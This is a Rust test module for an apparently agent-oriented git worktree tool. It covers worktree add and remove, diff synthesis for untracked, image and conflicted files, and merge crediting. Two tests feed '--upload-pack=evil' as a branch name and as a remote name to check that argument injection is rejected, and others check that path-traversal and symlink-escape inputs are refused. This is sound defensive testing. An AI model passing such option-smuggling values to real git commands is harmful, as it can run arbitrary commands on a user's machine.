        assert_eq!(git_output(&repo, &["config", "branch.klide/tester.base"]).unwrap().trim(), approved);
        assert!(worktree_add_from_commit_core(repo.clone(), "klide/tester".into(), None, None, noop_notify(), Some(approved.clone())).await.is_err(), "pinned dispatch cannot adopt an existing worktree");
        assert!(worktree_add_from_commit_core(repo.clone(), "implementation".into(), None, None, noop_notify(), Some(approved)).await.is_err(), "nor an existing branch");
        assert!(worktree_add_from_commit_core(repo.clone(), "unpinned".into(), None, None, noop_notify(), Some("main".into())).await.is_err());
        assert!(resolve_worktree_source(&repo, "missing-branch").is_err());
        assert!(resolve_worktree_source(&repo, "--help").is_err());
    }

    #[test]
    fn synthesized_new_file_diff_carries_a_hunk_header() {
        let diff = synthesize_new_file_diff("HAIKU.md", "old pane\nnew branch grows\n");
        assert!(diff.contains("new file mode 100644"));
        assert!(
            diff.contains("@@ -0,0 +1,2 @@"),
            "hunk header drives frontend line numbers: {diff}"
        );
        assert!(diff.contains("+old pane\n+new branch grows\n"));
        // An empty new file has nothing to number — no hunk header, no rows.
        let empty = synthesize_new_file_diff("empty.txt", "");
        assert!(!empty.contains("@@"));
    }

    /// The case Pierre hit reviewing a freshly created file: plain `git diff`
    /// shows nothing for an untracked file, so git_diff must synthesize a
    /// parseable new-file diff (with line numbers) instead of returning empty.
    #[tokio::test]
    async fn git_diff_synthesizes_a_diff_for_untracked_files() {
        let (base, repo) = temp_repo("untracked-diff");
        std::fs::write(
            std::path::Path::new(&repo).join("HAIKU.md"),
            "# Worktrees\n\nbranches drift apart\n",
        )
        .unwrap();

        let diff = git_diff(repo.clone(), "HAIKU.md".to_string(), false)
            .await
            .expect("untracked diff");
        assert_eq!(diff.additions, 3);
        assert!(diff.diff.contains("@@ -0,0 +1,3 @@"), "got: {}", diff.diff);
        assert!(diff.diff.contains("+# Worktrees"));

        // Staged view of the same untracked file stays empty (nothing staged),
        // and a TRACKED clean file yields an empty working diff.
        let staged = git_diff(repo.clone(), "HAIKU.md".to_string(), true)
            .await
            .expect("staged diff");
        assert!(staged.diff.trim().is_empty());
        let clean = git_diff(repo.clone(), "a.txt".to_string(), false)
            .await
            .expect("clean diff");
        assert!(clean.diff.trim().is_empty());
        let _ = std::fs::remove_dir_all(base);
    }

    /// The section's one answer has to say what asking file by file says, for
    /// every kind of file a working tree can hold.
    #[tokio::test]
    async fn git_diffs_answers_as_asking_for_each_file_does() {
        let (base, repo) = temp_repo("diffs-together");
        let dir = std::path::PathBuf::from(&repo);
        let write = |path: &str, text: &str| {
            let full = dir.join(path);
            std::fs::create_dir_all(full.parent().unwrap()).unwrap();
            std::fs::write(full, text).unwrap();
        };
        let numbered = |n: usize| (0..n).map(|i| format!("line {i}\n")).collect::<String>();
        for path in ["a.txt", "dir/b c.txt", "gone.txt", "moved.txt", "star[1].txt", "é.txt", "same.txt", "exec.sh"] {
            write(path, &numbered(40));
        }
        run_git(&repo, &["add", "."]).unwrap();
        run_git(&repo, &["commit", "-qm", "files"]).unwrap();
        for path in ["a.txt", "dir/b c.txt", "star[1].txt", "é.txt"] {
            write(path, &numbered(40).replace("line 7\n", "diff --git a/x b/x\nseven\n"));
        }
        std::fs::remove_file(dir.join("gone.txt")).unwrap();
        std::fs::rename(dir.join("moved.txt"), dir.join("to.txt")).unwrap();
        write("new é.txt", "fresh\n");
        write("empty.txt", "");
        std::fs::write(dir.join("new.png"), [0x89, b'P', b'N', b'G']).unwrap();
        std::fs::write(dir.join("latin.txt"), [0xe9, b'\n']).unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(dir.join("exec.sh"), std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        let paths: Vec<String> = [
            "a.txt", "dir/b c.txt", "gone.txt", "moved.txt", "to.txt", "star[1].txt", "é.txt", "same.txt",
            "exec.sh", "new.png", "new é.txt", "latin.txt", "empty.txt", "not-there.txt",
        ].map(String::from).to_vec();
        for staged in [false, true] {
            if staged {
                run_git(&repo, &["add", "-A"]).unwrap();
            }
            let text: Vec<&str> = paths.iter().map(String::as_str).collect();
            assert!(diffs_together(&repo, &text, staged).unwrap().len() >= 9, "answered together, staged={staged}");
            let all = git_diffs(repo.clone(), paths.clone(), staged).await.unwrap();
            // An untracked file that isn't text can't be shown, and says so.
            assert_eq!(all.failed.iter().map(|f| f.path.as_str()).collect::<Vec<_>>(), if staged { vec![] } else { vec!["latin.txt"] });
            assert_eq!(all.diffs.len() + all.failed.len(), paths.len());
            assert!(all.diffs.iter().map(|d| &d.path).eq(paths.iter().filter(|p| staged || *p != "latin.txt")));
            assert_eq!(all.diffs.iter().filter(|d| d.image.is_some()).map(|d| d.path.as_str()).collect::<Vec<_>>(), ["new.png"]);
            for diff in all.diffs {
                let alone = file_diff(&repo, diff.path.clone(), staged).unwrap();
                assert_eq!(diff.diff, alone.diff, "{} staged={staged}", diff.path);
                assert_eq!((diff.additions, diff.deletions), (alone.additions, alone.deletions));
            }
        }
        let _ = std::fs::remove_dir_all(base);
    }

    /// A conflicted file's diff has another shape, so the section falls back to
    /// asking for each file.
    #[tokio::test]
    async fn git_diffs_survives_a_conflict() {
        let (base, repo) = temp_repo("diffs-conflict");
        let dir = std::path::PathBuf::from(&repo);
        for name in ["a.txt", "b.txt"] {
            std::fs::write(dir.join(name), "base\n").unwrap();
        }
        run_git(&repo, &["add", "."]).unwrap();
        run_git(&repo, &["commit", "-qm", "base"]).unwrap();
        run_git(&repo, &["checkout", "-qb", "other"]).unwrap();
        std::fs::write(dir.join("a.txt"), "theirs\n").unwrap();
        run_git(&repo, &["commit", "-qam", "theirs"]).unwrap();
        run_git(&repo, &["checkout", "-q", "-"]).unwrap();
        std::fs::write(dir.join("a.txt"), "ours\n").unwrap();
        run_git(&repo, &["commit", "-qam", "ours"]).unwrap();
        let _ = std::process::Command::new("git").args(["-C", &repo, "merge", "-q", "other"]).output().unwrap();
        std::fs::write(dir.join("b.txt"), "changed\n").unwrap();
        let all = git_diffs(repo.clone(), vec!["a.txt".into(), "b.txt".into()], false).await.unwrap();
        assert!(all.diffs[0].diff.starts_with("diff --cc a.txt"), "{}", all.diffs[0].diff);
        assert!(all.diffs[1].diff.contains("+changed"));
        let _ = std::fs::remove_dir_all(base);
    }

    #[tokio::test]
    async fn git_diff_images_compare_index_worktree_and_head_bytes() {
        use base64::Engine;
        let (base, repo) = temp_repo("image-diff");
        let path = std::path::Path::new(&repo).join("picture.PNG");
        let uri = |bytes: &[u8]| {
            format!(
                "data:image/png;base64,{}",
                base64::engine::general_purpose::STANDARD.encode(bytes)
            )
        };
        // Deliberately non-UTF8 bytes: image diffs must never use a text reader.
        std::fs::write(&path, [0x89, 0xff, 1]).unwrap();
        let new = serde_json::to_value(
            git_diff(repo.clone(), "picture.PNG".into(), false)
                .await
                .unwrap(),
        )
        .unwrap();
        assert!(new["image"]["before"].is_null());
        assert_eq!(new["image"]["after"]["dataUri"], uri(&[0x89, 0xff, 1]));
        run_git(&repo, &["add", "--", "picture.PNG"]).unwrap();
        run_git(&repo, &["commit", "-m", "image"]).unwrap();
        std::fs::write(&path, [0x89, 0xff, 2]).unwrap();
        run_git(&repo, &["add", "--", "picture.PNG"]).unwrap();
        std::fs::write(&path, [0x89, 0xff, 3]).unwrap();
        let work = serde_json::to_value(
            git_diff(repo.clone(), "picture.PNG".into(), false)
                .await
                .unwrap(),
        )
        .unwrap();
        assert_eq!(work["image"]["before"]["dataUri"], uri(&[0x89, 0xff, 2]));
        assert_eq!(work["image"]["after"]["dataUri"], uri(&[0x89, 0xff, 3]));
        let staged = serde_json::to_value(
            git_diff(repo.clone(), "picture.PNG".into(), true)
                .await
                .unwrap(),
        )
        .unwrap();
        assert_eq!(staged["image"]["before"]["dataUri"], uri(&[0x89, 0xff, 1]));
        assert_eq!(staged["image"]["after"]["dataUri"], uri(&[0x89, 0xff, 2]));
        std::fs::remove_file(&path).unwrap();
        let deleted = serde_json::to_value(
            git_diff(repo.clone(), "picture.PNG".into(), false)
                .await
                .unwrap(),
        )
        .unwrap();
        assert!(deleted["image"]["after"].is_null());
        run_git(&repo, &["add", "--", "picture.PNG"]).unwrap();
        let deleted = serde_json::to_value(
            git_diff(repo.clone(), "picture.PNG".into(), true)
                .await
                .unwrap(),
        )
        .unwrap();
        assert_eq!(deleted["image"]["before"]["dataUri"], uri(&[0x89, 0xff, 1]));
        assert!(deleted["image"]["after"].is_null());
        let _ = std::fs::remove_dir_all(base);
    }

    #[tokio::test]
    async fn git_diff_images_handle_unborn_head_svg_size_and_containment() {
        let (base, repo) = temp_repo("image-diff-limits");
        // Orphan index: a staged addition in a repository without HEAD.
        run_git(&repo, &["checkout", "--orphan", "fresh"]).unwrap();
        run_git(&repo, &["rm", "-rf", "."]).unwrap();
        let path = std::path::Path::new(&repo).join("image with spaces.svg");
        std::fs::write(&path, "<svg xmlns=\"http://www.w3.org/2000/svg\"/>").unwrap();
        run_git(&repo, &["add", "--", "image with spaces.svg"]).unwrap();
        let staged = serde_json::to_value(
            git_diff(repo.clone(), "image with spaces.svg".into(), true)
                .await
                .unwrap(),
        )
        .unwrap();
        assert!(staged["image"]["before"].is_null());
        assert!(staged["image"]["after"]["dataUri"]
            .as_str()
            .unwrap()
            .starts_with("data:image/svg+xml;base64,"));
        let large = std::path::Path::new(&repo).join("large.png");
        std::fs::File::create(large)
            .unwrap()
            .set_len(crate::workspace::USER_MAX_READ_BYTES + 1)
            .unwrap();
        let oversized = serde_json::to_value(
            git_diff(repo.clone(), "large.png".into(), false)
                .await
                .unwrap(),
        )
        .unwrap();
        assert!(oversized["image"]["after"]["error"]
            .as_str()
            .unwrap()
            .contains("too large"));
        assert!(git_diff(repo.clone(), "../outside.png".into(), false)
            .await
            .is_err());
        #[cfg(unix)]
        {
            let outside = base.join("outside.png");
            std::fs::write(&outside, "private").unwrap();
            std::os::unix::fs::symlink(outside, std::path::Path::new(&repo).join("link.png"))
                .unwrap();
            let linked = serde_json::to_value(
                git_diff(repo.clone(), "link.png".into(), false)
                    .await
                    .unwrap(),
            )
            .unwrap();
            assert!(linked["image"]["after"]["dataUri"].is_null());
            assert!(linked["image"]["after"]["error"].is_string());
        }
        let _ = std::fs::remove_dir_all(base);
    }

    #[tokio::test]
    async fn worktree_add_applies_the_fleet_recipe() {
        let (base, repo) = temp_repo("wt-recipe");

        let wt = worktree_add_core(
            repo.clone(),
            "klide/test-run".into(),
            Some(vec![]),
            None,
            noop_notify(),
        )
        .await
        .unwrap();
        assert_eq!(wt.branch, "klide/test-run");
        assert!(std::path::Path::new(&wt.path).join(".git").exists());
        // New branch records what it forked from, and a bare `git push` from
        // the worktree will publish the branch (autoSetupRemote).
        assert_eq!(
            git_output(&repo, &["config", "--get", "branch.klide/test-run.base"])
                .unwrap()
                .trim(),
            "main"
        );
        assert_eq!(
            git_output(&repo, &["config", "--get", "push.autoSetupRemote"])
                .unwrap()
                .trim(),
            "true"
        );

        // Re-adding is idempotent: same path back, no error.
        let again = worktree_add_core(
            repo.clone(),
            "klide/test-run".into(),
            Some(vec![]),
            None,
            noop_notify(),
        )
        .await
        .unwrap();
        assert_eq!(again.path, wt.path);

        // A worktree dir deleted by hand leaves a stale registration that
        // claims the branch; the prune-before-add must revive it cleanly.
        std::fs::remove_dir_all(&wt.path).unwrap();
        let revived = worktree_add_core(
            repo.clone(),
            "klide/test-run".into(),
            Some(vec![]),
            None,
            noop_notify(),
        )
        .await
        .unwrap();
        assert_eq!(revived.path, wt.path);
        assert!(std::path::Path::new(&revived.path).join(".git").exists());

        // `<repo>-worktrees` is a sibling of the repo inside `base`, so this
        // sweeps the worktree checkouts too.
        let _ = std::fs::remove_dir_all(&base);
    }

    /// The race failure path: a fresh worktree holding only recipe artifacts
    /// (a non-ignored `.env` copy) must be removable without --force once the
    /// artifacts are cleaned, and the branch created for it must go too —
    /// while real (non-listed) content still blocks a non-force removal.
    #[tokio::test]
    async fn worktree_remove_cleans_recipe_artifacts_and_the_created_branch() {
        let (base, repo) = temp_repo("wt-discard");
        let wt = worktree_add_core(
            repo.clone(),
            "klide/race-x-1".into(),
            Some(vec![]),
            None,
            noop_notify(),
        )
        .await
        .unwrap();
        // Untracked, not ignored — exactly the copy that makes bare
        // `git worktree remove` refuse.
        std::fs::write(std::path::Path::new(&wt.path).join(".env"), "K=1").unwrap();

        // An escaping cleanup path is rejected before anything is touched.
        let escape = git_worktree_remove(
            repo.clone(),
            wt.path.clone(),
            Some(false),
            Some(vec!["../outside".into()]),
            None,
        )
        .await;
        assert!(escape.unwrap_err().contains("Invalid cleanup path"));

        git_worktree_remove(
            repo.clone(),
            wt.path.clone(),
            Some(false),
            Some(vec![".env".into()]),
            Some("klide/race-x-1".into()),
        )
        .await
        .expect("clean removal");
        assert!(!std::path::Path::new(&wt.path).exists());
        assert!(
            run_git(
                &repo,
                &[
                    "show-ref",
                    "--verify",
                    "--quiet",
                    "refs/heads/klide/race-x-1"
                ]
            )
            .is_err(),
            "created branch is deleted with the discarded worktree"
        );
        assert!(
            git_output(&repo, &["config", "--get", "branch.klide/race-x-1.base"]).is_err(),
            "branch config section goes with the branch"
        );

        // Content NOT in clean_files still blocks a non-force removal.
        let wt2 = worktree_add_core(
            repo.clone(),
            "klide/race-x-2".into(),
            Some(vec![]),
            None,
            noop_notify(),
        )
        .await
        .unwrap();
        std::fs::write(std::path::Path::new(&wt2.path).join("work.txt"), "w").unwrap();
        let refused =
            git_worktree_remove(repo.clone(), wt2.path.clone(), Some(false), None, None).await;
        assert!(
            refused.is_err(),
            "dirty checkout survives non-force cleanup"
        );
        assert!(std::path::Path::new(&wt2.path).join("work.txt").exists());

        let _ = std::fs::remove_dir_all(&base);
    }

    #[tokio::test]
    async fn branch_diff_defaults_to_the_recorded_fork_base() {
        let (base, repo) = temp_repo("wt-diff-base");
        let wt = worktree_add_core(
            repo.clone(),
            "klide/diffed".into(),
            Some(vec![]),
            None,
            noop_notify(),
        )
        .await
        .unwrap();
        // Move main forward AFTER the fork, then commit a change in the
        // worktree — the merge-base diff must contain only the worktree's
        // change, and the base must come from branch.<name>.base, not from
        // whatever main now looks like.
        std::fs::write(std::path::Path::new(&repo).join("main-only.txt"), "m").unwrap();
        run_git(&repo, &["add", "."]).unwrap();
        run_git(&repo, &["commit", "-m", "main moves on"]).unwrap();
        std::fs::write(std::path::Path::new(&wt.path).join("feature.txt"), "f").unwrap();
        run_git(&wt.path, &["add", "."]).unwrap();
        run_git(&wt.path, &["commit", "-m", "worktree change"]).unwrap();

        let diff = git_branch_diff(repo.clone(), "klide/diffed".into(), None)
            .await
            .unwrap();
        assert_eq!(diff.base_branch, "main", "recorded fork base wins");
        assert!(diff.diff.contains("feature.txt"));
        assert!(
            !diff.diff.contains("main-only.txt"),
            "merge-base diff excludes base-branch drift"
        );

        let _ = std::fs::remove_dir_all(&base);
    }

    #[tokio::test]
    async fn worktree_add_respects_an_explicit_autosetupremote_choice() {
        let (base, repo) = temp_repo("wt-guard");
        // The user explicitly opted out — the recipe must not clobber that.
        run_git(&repo, &["config", "push.autoSetupRemote", "false"]).unwrap();
        worktree_add_core(
            repo.clone(),
            "klide/guarded".into(),
            Some(vec![]),
            None,
            noop_notify(),
        )
        .await
        .unwrap();
        assert_eq!(
            git_output(&repo, &["config", "--get", "push.autoSetupRemote"])
                .unwrap()
                .trim(),
            "false"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    /// Klide's own untracked state (`.klide/coordination/`) sits in every
    /// project it ran in; it must not read as "uncommitted changes". A
    /// tracked edit still refuses the merge.
    #[tokio::test]
    async fn worktree_merge_rejects_option_shaped_branch_names() {
        let (_base, repo) = temp_repo("merge-dash");
        let err = git_worktree_merge(repo, "--upload-pack=evil".into()).await.unwrap_err();
        assert!(err.contains("not a branch name"), "{err}");
    }

    #[tokio::test]
    async fn fetch_rejects_option_shaped_remote_names() {
        let (_base, repo) = temp_repo("fetch-dash");
        let err = git_fetch(repo, Some("--upload-pack=evil".into())).await.unwrap_err();
        assert!(err.contains("not a remote name"), "{err}");
    }

    #[tokio::test]
    async fn worktree_merge_ignores_untracked_files_but_not_tracked_edits() {
        let (base, repo) = temp_repo("wt-merge-untracked");
        run_git(&repo, &["checkout", "-b", "klide/worker-x"]).unwrap();
        std::fs::write(std::path::Path::new(&repo).join("fix.txt"), "w").unwrap();
        run_git(&repo, &["add", "."]).unwrap();
        run_git(&repo, &["commit", "-m", "work"]).unwrap();
        run_git(&repo, &["checkout", "main"]).unwrap();
        std::fs::create_dir_all(std::path::Path::new(&repo).join(".klide/coordination")).unwrap();
        std::fs::write(std::path::Path::new(&repo).join(".klide/coordination/events.jsonl"), "{}").unwrap();
        git_worktree_merge(repo.clone(), "klide/worker-x".into()).await.expect("untracked files do not block");

        run_git(&repo, &["checkout", "-b", "klide/worker-y"]).unwrap();
        std::fs::write(std::path::Path::new(&repo).join("y.txt"), "y").unwrap();
        run_git(&repo, &["add", "."]).unwrap();
        run_git(&repo, &["commit", "-m", "y"]).unwrap();
        run_git(&repo, &["checkout", "main"]).unwrap();
        std::fs::write(std::path::Path::new(&repo).join("fix.txt"), "edited").unwrap();
        let err = git_worktree_merge(repo.clone(), "klide/worker-y".into()).await.unwrap_err();
        assert!(err.contains("uncommitted changes"), "{err}");
        let _ = std::fs::remove_dir_all(&base);
    }

    /// Merging an agent branch stamps the provider's Co-Authored-By credit on
    /// the merge commit (Codex leaves none on its own commits); a plain branch
    /// keeps git's default message untouched.
    #[tokio::test]
    async fn worktree_merge_credits_the_agent_on_agent_branches() {
        let (base, repo) = temp_repo("wt-merge-credit");
        for (branch, file) in [
            ("codex/fix-thing", "codex.txt"),
            ("plain-branch", "plain.txt"),
        ] {
            run_git(&repo, &["checkout", "-b", branch]).unwrap();
            std::fs::write(std::path::Path::new(&repo).join(file), "w").unwrap();
            run_git(&repo, &["add", "."]).unwrap();
            run_git(&repo, &["commit", "-m", "work"]).unwrap();
            run_git(&repo, &["checkout", "main"]).unwrap();
            git_worktree_merge(repo.clone(), branch.to_string())
                .await
                .expect("merge succeeds");
        }
        // `--first-parent` walks main's mainline, so this is exactly the two
        // merge commits. A plain `-2` was flaky: every commit here is created
        // within the same second, so git's date-ordered walk could tie-break to
        // the branch's own "work" commit and miss the first merge entirely.
        let log = git_output(&repo, &["log", "--first-parent", "--format=%B", "-2"]).unwrap();
        assert!(
            log.contains("Merge branch 'codex/fix-thing'")
                && log.contains("Co-Authored-By: Codex <noreply@openai.com>"),
            "codex merge carries the credit trailer: {log}"
        );
        assert!(
            log.contains("Merge branch 'plain-branch'")
                && log.matches("Co-Authored-By").count() == 1,
            "plain merge keeps git's default message: {log}"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn count_diff_lines_ignores_file_headers() {
        let diff = "\
diff --git a/f b/f
--- a/f
+++ b/f
@@ -1,2 +1,3 @@
 context line
-removed line
+added one
+added two";
        // The +++/--- file headers must not be counted as additions/deletions;
        // the @@ hunk header and the context line count as neither.
        assert_eq!(count_diff_lines(diff), (2, 1));
    }

    #[test]
    fn count_diff_lines_empty_diff_is_zero() {
        assert_eq!(count_diff_lines(""), (0, 0));
    }

    #[test]
    fn porcelain_timestamp_parses_seconds_and_tolerates_junk() {
        assert_eq!(parse_porcelain_timestamp("1700000000"), 1_700_000_000);
        assert_eq!(parse_porcelain_timestamp("  123 "), 123); // trimmed
        assert_eq!(parse_porcelain_timestamp(""), 0); // empty → 0
        assert_eq!(parse_porcelain_timestamp("not-a-number"), 0); // junk → 0
    }

    /// Every `git_*` command the app registers must have a wrapper in
    /// `src/ipc/git.ts`.
    ///
    /// The wire had 37 raw `invoke("git_…")` sites across nine files before that
    /// adapter existed, and the drift that produced was not hypothetical: three
    /// TypeScript type names had wandered from the Rust structs they mirror,
    /// `GitBranchDiffSummary` was written out verbatim in two components, and
    /// `git_diff` was declared two different ways — once fully, once as an inline
    /// `{additions, deletions}`. This test is what stops the next command from
    /// starting that over: adding one to the `invoke_handler` without a wrapper
    /// fails the build.
    #[test]
    fn every_git_command_has_a_frontend_wrapper() {
        let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR"));
        let lib = std::fs::read_to_string(root.join("src/lib.rs")).expect("read src/lib.rs");
        let adapter =
            std::fs::read_to_string(root.join("../src/ipc/git.ts")).expect("read src/ipc/git.ts");

        // The registration list is `generate_handler![ … ]`; take the git names
        // out of it rather than off the `pub(crate) fn` definitions, since
        // registration is what actually exposes a command to the frontend.
        let start = lib
            .find("generate_handler!")
            .expect("generate_handler! in lib.rs");
        // The list closes with `])`; a lone `]` can be a `#[cfg(...)]` on an entry.
        let end = lib[start..].find("])").expect("end of handler list") + start;
        // Match the whole git/GitHub family, not just the `git_` prefix. The
        // prefix filter had a blind spot, and the drift it was written to stop
        // had already re-formed inside it: `create_pr` and
        // `github_commit_avatars` are registered git-domain commands that do not
        // start with `git_`, and both were raw `invoke` calls in components that
        // imported this very adapter for everything else.
        let mut registered: Vec<&str> = lib[start..end]
            .split(|c: char| !(c.is_alphanumeric() || c == '_'))
            .filter(|token| {
                token.starts_with("git_") || token.starts_with("github_") || *token == "create_pr"
            })
            .collect();
        registered.sort_unstable();
        registered.dedup();
        assert!(
            registered.len() >= 20,
            "only found {} git commands — the parse is wrong, not the code",
            registered.len()
        );

        let missing: Vec<&str> = registered
            .iter()
            .copied()
            .filter(|command| !adapter.contains(&format!("\"{command}\"")))
            .collect();
        assert!(
            missing.is_empty(),
            "registered but absent from src/ipc/git.ts: {missing:?} — add a wrapper \
there instead of calling invoke() directly"
        );
    }
}
